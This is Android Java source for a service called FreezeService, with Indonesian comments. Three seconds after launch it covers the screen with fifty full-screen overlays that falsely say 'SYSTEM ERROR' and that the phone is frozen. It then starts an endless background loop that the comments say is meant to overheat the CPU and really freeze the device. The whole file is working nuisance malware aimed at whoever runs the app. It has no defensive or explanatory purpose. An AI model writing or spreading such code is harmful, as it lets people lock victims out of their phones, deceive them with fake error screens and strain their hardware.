package com.zvorrs.freeze;

import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.graphics.Color;
import android.graphics.PixelFormat;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.view.Gravity;
import android.view.View;
import android.view.WindowManager;
import android.widget.TextView;
import java.util.Random;

public class FreezeService extends Service {
    private WindowManager wm;
    private Handler handler = new Handler(Looper.getMainLooper());

    @Override
    public void onCreate() {
        super.onCreate();
        wm = (WindowManager) getSystemService(Context.WINDOW_SERVICE);
        // Delay 3 detik setelah app dibuka, baru mulai nge-freeze
        handler.postDelayed(this::startFreeze, 3000);
    }

    private void startFreeze() {
        // Trik 1: Bikin banyak layar overlay kosong yang nutupin HP
        for (int i = 0; i < 50; i++) {
            TextView tv = new TextView(this);
            tv.setText("SYSTEM ERROR\nHP LU FREEZE!");
            tv.setTextColor(Color.WHITE);
            tv.setTextSize(24f);
            tv.setGravity(Gravity.CENTER);
            tv.setBackgroundColor(Color.BLACK);

            int type = (Build.VERSION.SDK_INT >= 26)
                ? WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                : WindowManager.LayoutParams.TYPE_PHONE;

            WindowManager.LayoutParams params = new WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                type,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE,
                PixelFormat.TRANSLUCENT);

            // Kasih sedikit transparansi biar makin pusing
            params.alpha = 0.95f;
            try {
                wm.addView(tv, params);
            } catch (Exception ignored) {}
        }

        // Trik 2: Infinite loop di background thread biar CPU kepanasan (Freeze beneran)
        new Thread(() -> {
            Random r = new Random();
            while (true) {
                // Ngejalanin kalkulasi kosong non-stop
                double x = Math.sin(r.nextDouble()) * Math.cos(r.nextDouble());
            }
        }).start();
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }
}
